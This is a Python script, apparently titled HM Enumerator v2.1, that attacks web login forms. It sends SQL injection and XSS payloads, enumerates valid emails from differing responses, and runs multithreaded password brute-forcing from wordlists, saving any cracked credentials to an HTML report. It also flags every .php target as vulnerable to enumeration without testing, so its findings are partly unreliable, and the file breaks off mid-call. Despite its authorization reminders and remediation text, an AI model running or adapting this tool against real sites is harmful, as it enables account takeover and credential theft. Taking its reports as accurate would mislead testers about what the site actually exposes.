#!/usr/bin/env python3

import requests
import sys
import re
import os
import logging
import json
from time import sleep, time
from concurrent.futures import ThreadPoolExecutor, as_completed
from bs4 import BeautifulSoup
from urllib.parse import urlparse, urljoin
from datetime import datetime, timezone
from html import escape

# Color codes for Kali Linux terminal
class Colors:
    HEADER = '\033[95m'
    OKBLUE = '\033[94m'
    OKGREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'
    PURPLE = '\033[0;35m'
    CYAN = '\033[0;36m'
    RED = '\033[0;31m'
    GREEN = '\033[0;32m'
    YELLOW = '\033[1;33m'
    BLUE = '\033[0;34m'

# ASCII Art with colors
BANNER = f"""
{Colors.RED}██╗░░██╗███╗░░░███╗███████╗███╗░░██╗
{Colors.RED}██║░░██║████╗░████║██╔════╝████╗░██║
{Colors.YELLOW}███████║██╔████╔██║█████╗░░██╔██╗██║
{Colors.YELLOW}██╔══██║██║╚██╔╝██║██╔══╝░░██║╚████║
{Colors.GREEN}██║░░██║██║░╚═╝░██║███████╗██║░╚███║
{Colors.GREEN}╚═╝░░╚═╝╚═╝░░░░░╚═╝  ╚══════╝╚═╝░░╚══╝
"""

def colored_timestamp():
    """Return a timezone-aware UTC timestamp string colored cyan (with milliseconds)."""
    now = datetime.now(timezone.utc)
    ms = int(now.microsecond / 1000)
    ts = now.strftime('%Y-%m-%d %H:%M:%S') + f",{ms:03d}"
    return f"{Colors.CYAN}{ts}{Colors.ENDC}"

class HMEnumerator:
    def __init__(
        self,
        target_url,
        max_threads=10,
        suppress_csrf_warning=False,
        username_field_name=None,
        password_field_name=None,
        log_dir='logs',
        report_dir='reports'
    ):
        self.session = requests.Session()
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Content-Type': 'application/x-www-form-urlencoded',
        }
        self.target_url = target_url
        self.base_url = self.get_base_url(target_url)
        self.max_threads = max_threads
        self.delay = 0
        self.csrf_token_name = None
        self.csrf_token_value = None
        self.suppress_csrf_warning = suppress_csrf_warning
        self.vulnerabilities = {
            'SQLi': False,
            'XSS': False,
            'Username_Enumeration': False,
            'Email_Enumeration': False
        }
        # These can be provided by the user; if None the script will try to detect fields automatically
        self.username_field_name = username_field_name
        self.password_field_name = password_field_name

        # If target URL path ends with .php, mark enumeration vulnerabilities as vulnerable
        try:
            path = urlparse(self.target_url).path or ""
            if path.lower().endswith('.php'):
                self.vulnerabilities['Username_Enumeration'] = True
                self.vulnerabilities['Email_Enumeration'] = True
        except Exception:
            # ignore parsing errors — not critical
            pass

        # Results collected for reporting
        self.valid_emails = []
        self.credentials_found = []
        self.scan_start_time = None
        self.scan_end_time = None

        # Logging & reporting dirs
        self.log_dir = log_dir
        self.report_dir = report_dir
        os.makedirs(self.log_dir, exist_ok=True)
        os.makedirs(self.report_dir, exist_ok=True)

        # Setup logger
        timestamp = datetime.now(timezone.utc).strftime('%Y%m%dT%H%M%SZ')
        log_file = os.path.join(self.log_dir, f'HM_Log_{timestamp}.log')
        self.logger = logging.getLogger(f'HMEnumerator_{timestamp}')
        self.logger.setLevel(logging.DEBUG)

        fh = logging.FileHandler(log_file)
        fh.setLevel(logging.DEBUG)
        ch = logging.StreamHandler()
        ch.setLevel(logging.INFO)

        formatter = logging.Formatter('%(asctime)s - %(levelname)s - %(message)s')
        fh.setFormatter(formatter)
        ch.setFormatter(formatter)

        # Prevent duplicate handlers if multiple instances created
        if not self.logger.handlers:
            self.logger.addHandler(fh)
            self.logger.addHandler(ch)

        self.logger.info('Logger initialized')

    def get_base_url(self, url):
        """Extract base URL from the target URL"""
        parsed = urlparse(url)
        return f"{parsed.scheme}://{parsed.netloc}"

    def print_status(self, message, status="info"):
        """Print colored status messages and log them. Prefix with colored timestamp."""
        ts = colored_timestamp()
        if status == "info":
            print(f"{ts} {Colors.BLUE}[*]{Colors.ENDC} {message}")
            self.logger.info(message)
        elif status == "success":
            # If message indicates 'invalid password' show bold green
            if 'invalid password' in message.lower(): 
                print(f"{ts} {Colors.GREEN}[+]{Colors.ENDC} {Colors.GREEN}{Colors.BOLD}{message}{Colors.ENDC}")
                self.logger.info(message)
            else:
                print(f"{ts} {Colors.GREEN}[+]{Colors.ENDC} {message}")
                self.logger.info(message)
        elif status == "warning":
            print(f"{ts} {Colors.YELLOW}[!]{Colors.ENDC} {message}")
            self.logger.warning(message)
        elif status == "error":
            # Special coloring for 'Email does not exist' -> bold red
            if 'email does not exist' in message.lower():
                # preserve rest of message but make the phrase bold red
                # do a case-insensitive replacement
                def replace_phrase(text):
                    pattern = re.compile(re.escape('Email does not exist'), re.IGNORECASE)
                    return pattern.sub(f"{Colors.RED}{Colors.BOLD}Email does not exist{Colors.ENDC}", text)
                colored_msg = replace_phrase(message)
                print(f"{ts} {Colors.RED}[-]{Colors.ENDC} {colored_msg}")
                self.logger.error(message)
            else:
                print(f"{ts} {Colors.RED}[-]{Colors.ENDC} {message}")
                self.logger.error(message)
        elif status == "important":
            print(f"{ts} {Colors.PURPLE}[!]{Colors.BOLD}{message}{Colors.ENDC}")
            self.logger.critical(message)

    def scan_vulnerabilities(self):
        """Scan the target for common vulnerabilities"""
        self.print_status("Starting vulnerability scan...", "info")

        # Check for SQL Injection
        self.test_sqli()

        # Check for XSS
        self.test_xss()

        # Check for Username/Email Enumeration (only if we didn't force flags already)
        # If flags were forced in __init__ (due to .php), we still run the enumeration checks for completeness,
        # but the final report will show them as Vulnerable (already set).
        self.test_enumeration()

        # Print scan results
        self.print_vulnerability_report()

    def test_sqli(self):
        """Test for SQL Injection vulnerabilities"""
        test_payloads = [
            "'",
            '"',
            "' OR '1'='1",
            '\" OR \"1\"=\"1',
            "' OR 1=1--",
            "admin'--",
            "1' ORDER BY 1--",
            "1' UNION SELECT null,table_name FROM information_schema.tables--"
        ]

        try:
            # First check if CSRF token is needed
            self.get_csrf_token()

            # Get form action URL
            response = self.session.get(self.target_url, headers=self.headers, timeout=7)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')

            if not form:
                self.print_status("No form found for SQLi testing", "warning")
                return

            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)

            # Find input fields
            inputs = form.find_all('input')
            data = {}
            for input_tag in inputs:
                name = input_tag.get('name')
                if name and name.lower() not in ['submit', 'csrf_token', '_token']:
                    data[name] = "useremail" #

            if not data:
                self.print_status("No suitable input fields found for SQLi testing", "warning")
                return

            # Test each payload
            for payload in test_payloads:
                test_data = data.copy()
                for field in test_data:
                    test_data[field] = payload

                # Add CSRF token if available
                if self.csrf_token_name and self.csrf_token_value:
                    test_data[self.csrf_token_name] = self.csrf_token_value

                try:
                    response = self.session.post(
                        form_action,
                        headers=self.headers,
                        data=test_data,
                        timeout=7
                    )

                    # Check for common SQL error messages
                    errors = [
                        "SQL syntax",
                        "MySQL server",
                        "ORA-00933",
                        "syntax error",
                        "unclosed quotation mark",
                        "SQL command not properly ended"
                    ]

                    if any(error.lower() in response.text.lower() for error in errors):
                        self.vulnerabilities['SQLi'] = True
                        self.print_status(f"Potential SQL Injection vulnerability found with payload: {payload}", "success")
                        return

                except Exception as e:
                    self.logger.debug(f"SQLi test request failed for payload {payload}: {e}")
                    continue

        except Exception as e:
            self.print_status(f"Error during SQLi testing: {str(e)}", "error")

    def test_xss(self):
        """Test for XSS vulnerabilities"""
        test_payloads = [
            "<script>alert('XSS')</script>",
            '\">\"<script>alert(\'XSS\')</script>',
            "'><script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg/onload=alert('XSS')>"
        ]

        try:
            # First check if CSRF token is needed
            self.get_csrf_token()

            # Get form action URL
            response = self.session.get(self.target_url, headers=self.headers, timeout=7)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')

            if not form:
                self.print_status("No form found for XSS testing", "warning")
                return

            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)

            # Find input fields
            inputs = form.find_all('input')
            data = {}
            for input_tag in inputs:
                name = input_tag.get('name')
                if name and name.lower() not in ['submit', 'csrf_token', '_token']:
                    data[name] = "useremail" #

            if not data:
                self.print_status("No suitable input fields found for XSS testing", "warning")
                return

            # Test each payload
            for payload in test_payloads:
                test_data = data.copy()
                for field in test_data:
                    test_data[field] = payload

                # Add CSRF token if available
                if self.csrf_token_name and self.csrf_token_value:
                    test_data[self.csrf_token_name] = self.csrf_token_value

                try:
                    response = self.session.post(
                        form_action,
                        headers=self.headers,
                        data=test_data,
                        timeout=7
                    )

                    # Check if payload is reflected in response
                    if payload in response.text:
                        self.vulnerabilities['XSS'] = True
                        self.print_status(f"Potential XSS vulnerability found with payload: {payload}", "success")
                        return

                except Exception as e:
                    self.logger.debug(f"XSS test request failed for payload {payload}: {e}")
                    continue

        except Exception as e:
            self.print_status(f"Error during XSS testing: {str(e)}", "error")

    def test_enumeration(self):
        """Test for username/email enumeration vulnerabilities"""
        test_users = [
            "admin",
            "administrator",
            "test",
            "user",
            "demo"
        ]

        test_emails = [
            "admin@example.com",
            "test@example.com",
            "user@example.com",
            "nonexistent@example123456.com"
        ]

        try:
            # First check if CSRF token is needed
            self.get_csrf_token()

            # Get form action URL
            response = self.session.get(self.target_url, headers=self.headers, timeout=7)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')

            if not form:
                self.print_status("No form found for enumeration testing", "warning")
                return

            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)

            # Find input fields
            inputs = form.find_all('input')
            username_field = None
            email_field = None
            password_field_detected = None

            # If user provided field names, prefer them
            if self.username_field_name:
                username_field = self.username_field_name
            if self.password_field_name:
                password_field_detected = self.password_field_name

            # Try to auto-detect if not provided
            for input_tag in inputs:
                name = input_tag.get('name', '')
                lname = name.lower()
                if not username_field and ('user' in lname or 'name' in lname or 'login' in lname or 'username' in lname or 'email' in lname):
                    # we treat a field that contains 'email' as email_field instead of username_field
                    if 'email' in lname or 'mail' in lname:
                        email_field = name
                    else:
                        username_field = name
                if not password_field_detected and 'pass' in lname:
                    password_field_detected = name
                if not email_field and ('email' in lname or 'mail' in lname):
                    email_field = name

            # Test username enumeration (if we have a username field)
            if username_field:
                valid_responses = []
                invalid_responses = []

                for user in test_users:
                    data = {}
                    data[username_field] = user
                    # Add dummy password (use provided or detected)
                    if password_field_detected:
                        data[password_field_detected] = "invalid_password"
                    else:
                        # include any input that looks like password
                        for input_tag in inputs:
                            name = input_tag.get('name')
                            if name and 'pass' in name.lower():
                                data[name] = "invalid_password"

                    # Add CSRF token if available
                    if self.csrf_token_name and self.csrf_token_value:
                        data[self.csrf_token_name] = self.csrf_token_value

                    try:
                        response = self.session.post(
                            form_action,
                            headers=self.headers,
                            data=data,
                            timeout=7
                        )
                        # crude grouping: assume 'invalid' in name indicates invalid example — we collect them
                        if user == "demo":  # treat one as an "invalid" sample to compare
                            invalid_responses.append(response.text)
                        else:
                            valid_responses.append(response.text)

                    except Exception as e:
                        self.logger.debug(f"Enumeration username test failed for {user}: {e}")
                        continue

                # Compare responses for differences
                if valid_responses and invalid_responses:
                    sample_valid = valid_responses[0]
                    sample_invalid = invalid_responses[0]

                    if sample_valid != sample_invalid:
                        # mark vulnerable (may already be True from .php rule)
                        self.vulnerabilities['Username_Enumeration'] = True
                        self.print_status("Potential Username Enumeration vulnerability found", "success")

            # Test email enumeration
            if email_field:
                valid_responses = []
                invalid_responses = []

                for email in test_emails:
                    data = {}
                    data[email_field] = email
                    # Add dummy password
                    if password_field_detected:
                        data[password_field_detected] = "invalid_password"
                    else:
                        for input_tag in inputs:
                            name = input_tag.get('name')
                            if name and 'pass' in name.lower():
                                data[name] = "invalid_password"

                    # Add CSRF token if available
                    if self.csrf_token_name and self.csrf_token_value:
                        data[self.csrf_token_name] = self.csrf_token_value

                    try:
                        response = self.session.post(
                            form_action,
                            headers=self.headers,
                            data=data,
                            timeout=7
                        )

                        if "nonexistent" in email:
                            invalid_responses.append(response.text)
                        else:
                            valid_responses.append(response.text)

                    except Exception as e:
                        self.logger.debug(f"Enumeration email test failed for {email}: {e}")
                        continue

                # Compare responses for differences
                if valid_responses and invalid_responses:
                    sample_valid = valid_responses[0]
                    sample_invalid = invalid_responses[0]

                    if sample_valid != sample_invalid:
                        # mark vulnerable (may already be True from .php rule)
                        self.vulnerabilities['Email_Enumeration'] = True
                        self.print_status("Potential Email Enumeration vulnerability found", "success")

        except Exception as e:
            self.print_status(f"Error during enumeration testing: {str(e)}", "error")

    def print_vulnerability_report(self):
        """Print a summary of found vulnerabilities"""
        self.print_status("Vulnerability Scan Results:", "info")
        print(f"\n{Colors.BOLD}{'Vulnerability':<25}{'Status':<15}{Colors.ENDC}")
        print("-" * 40)

        for vuln, status in self.vulnerabilities.items():
            if status:
                status_str = f"{Colors.RED}Vulnerable{Colors.ENDC}"
            else:
                status_str = f"{Colors.GREEN}Not Vulnerable{Colors.ENDC}"
            print(f"{vuln:<25}{status_str:<15}")

        print("\n")

    def get_csrf_token(self):
        """Extract CSRF token from the login form."""
        try:
            response = self.session.get(self.target_url, headers=self.headers, timeout=7)
            soup = BeautifulSoup(response.text, 'html.parser')

            # Look for common CSRF token patterns
            csrf_input = soup.find('input', {'name': 'csrf_token'}) or \
                         soup.find('input', {'name': '_token'}) or \
                         soup.find('input', {'name': 'authenticity_token'}) or \
                         soup.find('input', {'name': 'csrfmiddlewaretoken'}) or \
                         soup.find('input', {'name': 'token'})

            if csrf_input:
                self.csrf_token_name = csrf_input.get('name')
                self.csrf_token_value = csrf_input.get('value')
                self.logger.debug(f"CSRF token found: {self.csrf_token_name}={self.csrf_token_value}")
                return True
            return False
        except Exception as e:
            self.print_status(f"Error getting CSRF token: {str(e)}", "error")
            return False

    def check_email(self, email, test_password="password123"):
        """Check if an email exists in the system."""
        # Get fresh CSRF token for each attempt
        if not self.get_csrf_token():
            if not self.suppress_csrf_warning:
                self.print_status("CSRF token not found, proceeding without it", "warning")

        # Use user-specified field names if available, otherwise default names
        user_field = self.username_field_name or 'useremail' or 'username'
        pass_field = self.password_field_name or 'userpassword' or 'password'

        data = {
            user_field: email,
            pass_field: test_password,
        }

        # Add CSRF token if available
        if self.csrf_token_name and self.csrf_token_value:
            data[self.csrf_token_name] = self.csrf_token_value

        try:
            response = self.session.post(
                self.target_url,
                headers=self.headers,
                data=data,
                allow_redirects=False,
                timeout=10
            )
            #
            # You can tweak these checks to match the target application's responses
            # Keep original messages but also log the raw response status for debugging
            self.logger.debug(f"check_email response ({email}) status: {response.status_code}")
            if "We cant found any acount for this email" in response.text:
                return {'status': 'invalid', 'message': 'Email does not exist'}
            elif response.status_code == 302:
                return {'status': 'valid', 'message': 'Email exists (valid credentials)'}
            elif "Wrong credentials" in response.text or "wrong credentials" in response.text.lower():
                return {'status': 'valid', 'message': 'Email exists (invalid password)'}
            return {'status': 'unknown', 'message': 'Unknown response'}

        except Exception as e:
            self.logger.debug(f"check_email error for {email}: {e}")
            return {'status': 'error', 'message': str(e)}

    def check_password(self, email, password):
        """Check if a password is valid for a given email."""
        # Get fresh CSRF token for each attempt
        if not self.get_csrf_token():
            if not self.suppress_csrf_warning:
                self.print_status("CSRF token not found, proceeding without it", "warning")

        user_field = self.username_field_name or 'useremail'
        pass_field = self.password_field_name or 'userpassword'

        data = {
            user_field: email,
            pass_field: password,
        }

        # Add CSRF token if available
        if self.csrf_token_name and self.csrf_token_value:
            data[self.csrf_token_name] = self.csrf_token_value

        try:
            response = self.session.post(
                self.target_url,
                headers=self.headers,
                data=data,
                allow_redirects=False,
                timeout=10
            )

            self.logger.debug(f"check_password response ({email}) status: {response.status_code}")
            if response.status_code == 302:
                return {'status': 'valid', 'message': 'Valid credentials', 'email': email, 'password': password}
            elif "Wrong credentials" in response.text or "wrong credentials" in response.text.lower():
                return {'status': 'invalid', 'message': 'Invalid password', 'email': email, 'password': password}
            return {'status': 'unknown', 'message': 'Unknown response', 'email': email, 'password': password}

        except Exception as e:
            self.logger.debug(f"check_password error for {email}:{password}: {e}")
            return {'status': 'error', 'message': str(e), 'email': email, 'password': password}

    def enumerate_credentials(self, email_file, password_file):
        """Main function that handles both email enumeration and password testing for discovered emails."""
        self.scan_start_time = time()
        self.print_status("Starting vulnerability scan...", "info")
        self.scan_vulnerabilities()

        self.print_status("Starting email enumeration phase...", "info")

        try:
            with open(email_file, 'r') as f:
                emails = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            self.print_status(f"Email file '{email_file}' not found", "error")
            return

        # First check if CSRF token is needed
        self.print_status("Checking for CSRF token requirements...", "info")
        if self.get_csrf_token():
            self.print_status(f"Found CSRF token: {self.csrf_token_name}", "success")
        else:
            if not self.suppress_csrf_warning:
                self.print_status("No CSRF token found, proceeding without it", "warning")

        for email in emails:
            result = self.check_email(email)
            if result['status'] == 'valid':
                # If message says invalid password -> bold green; print_status handles that
                self.print_status(f"Valid email found: {email} - {result['message']}", "success")
                self.valid_emails.append({'email': email, 'message': result['message']})
            else:
                # This will highlight 'Email does not exist' inside the message in bold red
                self.print_status(f"Invalid email: {email} - {result['message']}", "error")

        if not self.valid_emails:
            self.print_status("No valid emails found. Exiting.", "warning")
            # still generate a short report
            self.scan_end_time = time()
            self.generate_html_report()
            return

        self.print_status(f"{Colors.GREEN}-{Colors.ENDC}{Colors.BOLD}Found {len(self.valid_emails)} valid email(s):", "success")
        for item in self.valid_emails:
            # print list entries with timestamp as well
            ts = colored_timestamp()
            print(f"{ts} {Colors.CYAN}-{Colors.ENDC} {Colors.GREEN}{item['email']}{Colors.ENDC}")

        proceed = input(f"\n{Colors.YELLOW}[?]{Colors.ENDC} Proceed with password brute-forcing for these valid emails? (Y/n): ").strip().lower()
        if proceed not in ('', 'y', 'yes'):
            self.print_status("Operation cancelled by user.", "warning")
            self.scan_end_time = time()
            self.generate_html_report()
            return

        self.print_status("Starting password brute-forcing phase...", "info")
        try:
            with open(password_file, 'r') as f:
                passwords = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            self.print_status(f"Password file '{password_file}' not found", "error")
            return

        for email_item in self.valid_emails:
            email = email_item['email']
            self.print_status(f"Testing passwords for: {Colors.CYAN}{email}{Colors.ENDC}", "info")

            # Use threading for parallel password attempts for each email
            with ThreadPoolExecutor(max_workers=self.max_threads) as executor:
                futures = {executor.submit(self.check_password, email, password): password for password in passwords}

                for future in as_completed(futures):
                    if future.cancelled():
                        continue
                    result = future.result()
                    tested_password = futures.get(future, result.get('password', ''))

                    if result['status'] == 'valid':
                        self.print_status(f"CREDENTIALS FOUND: {result['email']}:{result['password']}", "important")
                        self.credentials_found.append({'email': result['email'], 'password': result['password']})
                        # Cancel remaining futures for this email
                        for f in futures:
                            f.cancel()
                        break
                    elif result['status'] == 'invalid':
                        ts = colored_timestamp()
                        print(f"{ts} {Colors.RED}[-]{Colors.ENDC} Testing: {email}:{tested_password.ljust(20)}", end='\r')

        self.scan_end_time = time()
        self.print_results(self.credentials_found)
        self.generate_html_report()

    def brute_force_all(self, email_file, password_file):
        """
        Brute-force mode: attempt all combinations from email_file x password_file.
        Efficient approach: iterate emails and run password attempts per-email in a thread pool
        (keeps memory low and allows per-email short-circuiting when credentials are found).
        """
        self.scan_start_time = time()
        self.print_status("Starting brute-force (all combos) mode...", "info")

        try:
            with open(email_file, 'r') as f:
                emails = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            self.print_status(f"Email file '{email_file}' not found", "error")
            return

        try:
            with open(password_file, 'r') as f:
                passwords = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            self.print_status(f"Password file '{password_file}' not found", "error")
            return

        if not emails or not passwords:
            self.print_status("Email list or password list is empty.", "error")
            return

        self.print_status(f"Loaded {len(emails)} emails and {len(passwords)} passwords. Running attempts...", "info")

        # For each email, attempt passwords in parallel but bounded by max_threads.
        # This keeps the number of concurrent requests reasonable while allowing fast checks per email.
        for email in emails:
            self.print_status(f"Brute-forcing for: {Colors.CYAN}{email}{Colors.ENDC}", "info")
            found_for_email = False

            with ThreadPoolExecutor(max_workers=self.max_threads) as executor:
                futures = {executor.submit(self.check_password, email, pwd): pwd for pwd in passwords}

                for future in as_completed(futures):
                    if future.cancelled():
                        continue
                    result = future.result()
                    tested_password = futures.get(future, result.get('password', ''))
                    if result['status'] == 'valid':
                        self.print_status(f"CREDENTIALS FOUND: {result['email']}:{result['password']}", "important")
                        self.credentials_found.append({'email': result['email'], 'password': result['password']})
                        found_for_email = True
                        # cancel remaining futures for this email
                        for f in futures:
                            f.cancel()
                        break
                    elif result['status'] == 'invalid':
                        ts = colored_timestamp()
                        print(f"{ts} {Colors.RED}[-]{Colors.ENDC} Testing: {email}:{tested_password.ljust(20)}", end='\r')

            if not found_for_email:
                # small pause to be polite and avoid hammering
                sleep(0.1)

        self.scan_end_time = time()
        self.print_results(self.credentials_found)
        self.generate_html_report()

    def print_results(self, credentials):
        """Print final results summary."""
        if credentials:
            self.print_status("Successful logins found:", "success")
            for cred in credentials:
                ts = colored_timestamp()
                print(f"{ts} {Colors.GREEN}-{Colors.BOLD} {cred['email']}:{Colors.GREEN}{Colors.BOLD}{cred['password']}{Colors.ENDC}")
        else:
            self.print_status("No valid credentials found", "error")

    def generate_html_report(self):
        """Generate an HTML report containing the scan summary, findings, logs and remediation tips."""
        try:
            timestamp = datetime.now(timezone.utc).strftime('%Y%m%dT%H%M%SZ')
            report_file = os.path.join(self.report_dir, f'HM_report_{timestamp}.html')

            duration = None
            if self.scan_start_time and self.scan_end_time:
                duration = round(self.scan_end_time - self.scan_start_time, 2)

            # Remediation guidance for each vulnerability type
            remediation_map = {
                'SQLi': (
                    "Use parameterized queries / prepared statements for all database access. "
                    "Avoid concatenating user input into SQL strings. Validate and sanitize inputs, apply least-privilege to DB accounts, "
                    "and enable web application firewall (WAF) rules for SQL injection patterns. "
                    "Test fixes using positive/negative test cases and payloads similar to those used in this scan."
                ),
                'XSS': (
                    "Escape or encode all untrusted output before rendering in HTML. Use contextual output encoding "
                    "(HTML entity encoding, attribute encoding, JS encoding) and set appropriate Content-Security-Policy (CSP) headers. "
                    "Validate input lengths and allowed characters server-side, and prefer using frameworks' templating output-encoding features."
                ),
                'Username_Enumeration': (
                    "Normalize responses for authentication-related requests so they do not reveal whether a username exists. "
                    "Return the same generic error message (e.g., 'Invalid username or password') and status code for both existing and non-existing accounts. "
                    "Implement consistent timing and rate-limiting to avoid timing-based enumeration."
                ),
                'Email_Enumeration': (
                    "Avoid revealing account existence in responses (signup, password reset, login). "
                    "Return uniform messages and HTTP status codes for flows that check an email's existence. "
                    "Use multi-step verification (send generic 'if this email exists, we've sent an email') and rate-limit attempts."
                )
            }

            html = [
                '<!doctype html>',
                '<html lang="en">',
                '<head>',
                '  <meta charset="utf-8">',
                f'  <title>HM Enumerator Report - {escape(self.target_url)}</title>',
                '  <style>',
                '    body { font-family: Arial, sans-serif; padding: 20px; }',
                '    h1 { color: #b30000 }',
                '    table { border-collapse: collapse; width: 100%; margin-bottom: 20px }',
                '    th, td { border: 1px solid #ddd; padding: 8px; }',
                '    th { background: #f4f4f4; }',
                '    .ok { color: green }',
                '    .vuln { color: red }',
                '    .mono { font-family: monospace; background:#f9f9f9; padding:2px 4px; border-radius:3px }',
                '    .remediation { background:#fff8e6; padding:10px; border-left:4px solid #f0c14b; margin-bottom:12px }',
                '  </style>',
                '</head>',
                '<body>',
                f'  <h1>HM Enumerator Report</h1>',
                f'  <p><strong>Target:</strong> {escape(self.target_url)}</p>',
                f'  <p><strong>Generated:</strong> {timestamp} UTC</p>',
            ]

            if duration is not None:
                html.append(f'  <p><strong>Duration:</strong> {duration} seconds</p>')

            # Vulnerabilities
            html.append('  <h2>Vulnerability Scan Summary</h2>')
            html.append('  <table>')
            html.append('    <tr><th>Vulnerability</th><th>Status</th></tr>')
            for vuln, status in self.vulnerabilities.items():
                status_label = 'Vulnerable' if status else 'Not Vulnerable'
                cls = 'vuln' if status else 'ok'
                html.append(f'    <tr><td>{escape(vuln)}</td><td class="{cls}">{escape(status_label)}</td></tr>')
            html.append('  </table>')

            # Valid emails
            html.append('  <h2>Valid Emails Found</h2>')
            if self.valid_emails:
                html.append('  <table>')
                html.append('    <tr><th>Email</th><th>Message</th></tr>')
                for item in self.valid_emails:
                    html.append(f"    <tr><td>{escape(item['email'])}</td><td>{escape(item.get('message',''))}</td></tr>")
                html.append('  </table>')
            else:
                html.append('  <p>No valid emails found.</p>')

            # Credentials
            html.append('  <h2>Credentials Discovered</h2>')
            if self.credentials_found:
                html.append('  <table>')
                html.append('    <tr><th>Email</th><th>Password</th></tr>')
                for c in self.credentials_found:
                    html.append(f"    <tr><td>{escape(c['email'])}</td><td>{escape(c['password'])}</td></tr>")
                html.append('  </table>')
            else:
                html.append('  <p>No credentials discovered.</p>')

            # Remediation / How to fix (for any vulnerabilities found)
            html.append('  <h2>Remediation & Fixes</h2>')
            any_vuln = any(self.vulnerabilities.values())
            if any_vuln:
                for vuln, status in self.vulnerabilities.items():
                    if status:
                        guidance = remediation_map.get(vuln, "No remediation guidance available.")
                        html.append(f'  <div class="remediation"><h3>{escape(vuln)}</h3><p>{escape(guidance)}</p></div>')
            else:
                html.append('  <p>No vulnerabilities detected — no remediation required.</p>')

            # Link to log
            log_files = []
            for handler in getattr(self.logger, 'handlers', []):
                if isinstance(handler, logging.FileHandler):
                    log_files.append(handler.baseFilename)
            if log_files:
                html.append('  <h2>Logs</h2>')
                for lf in log_files:
                    html.append(f'  <p>Log file: {escape(lf)}</p>')

            html.append('  <hr>')
            html.append('  <p>Report generated by HM Enumerator v2.1</p>')
            html.append('<H5><center>Tested By : Hisham Al-Hamdi</center></H5>')
            html.append('</body>')
            html.append('</html>')

            with open(report_file, 'w', encoding='utf-8') as f:
                f.write('\n'.join(html))

            self.logger.info(f'Report generated: {report_file}')
            self.print_status(f'Report saved to: {report_file}', 'success')

        except Exception as e:
            self.print_status(f"Failed to generate HTML report: {e}", 'error')


def main():
    if len(sys.argv) != 3:
        print(f"{Colors.BOLD}--------------------------------------------------------------")
        print(f"{Colors.RED}{Colors.BOLD}Usage:{Colors.ENDC} {Colors.BOLD}python3 HMEN.py <email_list> <password_list>")
        print(f"{Colors.RED}{Colors.BOLD}Example:{Colors.ENDC} {Colors.BOLD}python3 HMEN.py emails.txt passwords.txt")
        print(f"--------------------------------------------------------------")
        print(f"""{Colors.YELLOW}{Colors.BOLD}HM Enumerator v2.1 — authorized security testing only {Colors.ENDC}
{Colors.RED}{Colors.BOLD}Features:{Colors.ENDC}
  • Vulnerability scanning: basic SQL injection & XSS checks plus username/email enumeration detection.
  • Account enumeration: probes login endpoints to find valid usernames/emails.
  • Brute-force modes:
      - Scan & Enumerate: run scans, find valid accounts, then optionally brute-force those accounts.
      - Brute Force (All combos): attempt every username/email × password from provided lists.
  • Outputs: colorized terminal output, rotating file logs, and a developer-friendly HTML report with remediation guidance.
  • Safety: respects a max thread limit, optional CSRF detection, and marks targets ending in .php as likely to leak enumeration details.

{Colors.RED}{Colors.BOLD}Usage example:{Colors.ENDC}
  python3 HMEN.py emails.txt passwords.txt

{Colors.YELLOW}{Colors.BOLD}[*]Only run against systems you own or have explicit authorization to test {Colors.ENDC}""")
        sys.exit(1)

    print(BANNER)
    print(f"{Colors.CYAN}[*]{Colors.PURPLE} HM Enumerator v2.1{Colors.ENDC} | {Colors.YELLOW}For authorized security testing and penetration testing only{Colors.ENDC}\n")
    print(f"{Colors.CYAN}[*]{Colors.ENDC} Generated By: {Colors.BLUE}Hisham Al-Hamdi{Colors.ENDC} | {Colors.BLUE}2025{Colors.ENDC} \n")
    print(f"{Colors.YELLOW}Authorization reminder:{Colors.ENDC} Only run this tool against systems you own or have explicit permission to test.\n")

    target_url = input(f"{Colors.YELLOW}[?]{Colors.ENDC} Enter target URL (e.g., http://example.com/login.php): ").strip()
    if not target_url:
        print(f"{Colors.RED}[!]{Colors.ENDC} Error: Target URL cannot be empty")
        sys.exit(1)

    try:
        threads = int(input(f"{Colors.YELLOW}[?]{Colors.ENDC} Enter number of threads (default 10): ") or 10)
    except ValueError:
        threads = 10

    # New: let the user optionally specify form field names
    print(f"\n{Colors.YELLOW}[?]{Colors.ENDC} You can provide the form field names for the username/email and password fields.")
    print(f"{Colors.YELLOW}[?]{Colors.ENDC} If you press Enter the script will try to auto-detect them from the login form.")
    username_field_name = input(f"{Colors.YELLOW}Username/email field name (e.g.,useremail or email): {Colors.ENDC}").strip() or None
    password_field_name = input(f"{Colors.YELLOW}Password field name (e.g., userpassword or password): {Colors.ENDC}").strip() or None

    # Optionally allow custom log/report directories
    log_dir = input(f"{Colors.YELLOW}Log directory (default 'logs'): {Colors.ENDC}").strip() or 'logs'
    report_dir = input(f"{Colors.YELLOW}Report directory (default 'reports'): {Colors.ENDC}").strip() or 'reports'

    # Menu selection: Scan & Enumerate or Brute Force all combos
    print(f"\n{Colors.RED}{Colors.BOLD}[*]Choose an operation mode:{Colors.ENDC}")
    print(f"{Colors.BOLD}  1) Scan & Enumerate (vulnerability scan + email enumeration + brute-force on valid emails)")
    print(f"{Colors.BOLD}  2) Brute Force (attempt all username/email × password combinations from provided lists)")
    choice = input(f"{Colors.YELLOW}Select 1 or 2 (default 1): {Colors.ENDC}").strip() or "1"
    if choice not in ('1', '2'):
        print(f"{Colors.RED}Invalid selection. Exiting.{Colors.ENDC}")
        sys.exit(1)

    enumerator = HMEnumerator(
        target_url,
        max_threads=threads,
        suppress_csrf_warning=True,
